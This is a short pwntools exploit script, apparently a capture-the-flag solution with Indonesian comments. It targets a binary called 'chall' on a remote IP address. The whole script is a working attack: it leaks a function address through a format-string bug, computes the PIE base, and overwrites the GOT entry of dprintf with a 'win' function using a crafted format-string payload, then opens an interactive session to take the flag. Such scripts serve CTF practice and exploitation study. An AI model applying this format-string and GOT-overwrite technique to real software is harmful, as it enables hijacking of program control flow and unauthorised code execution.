from pwn import *

# WAJIB: Atur arsitektur dan load binary untuk mencari alamat GOT otomatis
context.arch = 'amd64'
exe = ELF('./chall')
context.binary = exe

# io = process('./chall')
io = remote('178.128.24.96', 432)

# --- TAHAP 1: LEAK PIE BASE ---
# Kita hanya butuh leak alamat win (offset 1)
io.sendlineafter(b"siapa?\n", b"%1$p")

io.recvuntil(b"catat nama dulu ya:\n")
win_leak = io.recvline().decode().strip()
win_addr = int(win_leak, 16)

# Hitung PIE Base (Alamat Win - Offset Win di binary)
exe.address = win_addr - 0x1310

# Target kita sekarang adalah letak dprintf di memori GOT
target_addr = exe.got['dprintf']

log.success(f"Win Address: {hex(win_addr)}")
log.success(f"PIE Base: {hex(exe.address)}")
log.success(f"Target dprintf GOT: {hex(target_addr)}")

# --- TAHAP 2: WRITE KE GOT ---
# Tulis alamat win ke dalam tabel GOT milik dprintf
# Saat dprintf dipanggil, win yang akan tereksekusi!
payload = fmtstr_payload(70, {target_addr: win_addr})

io.sendlineafter(b"curhat terakhir:\n", payload)

# Ambil flag
io.interactive()
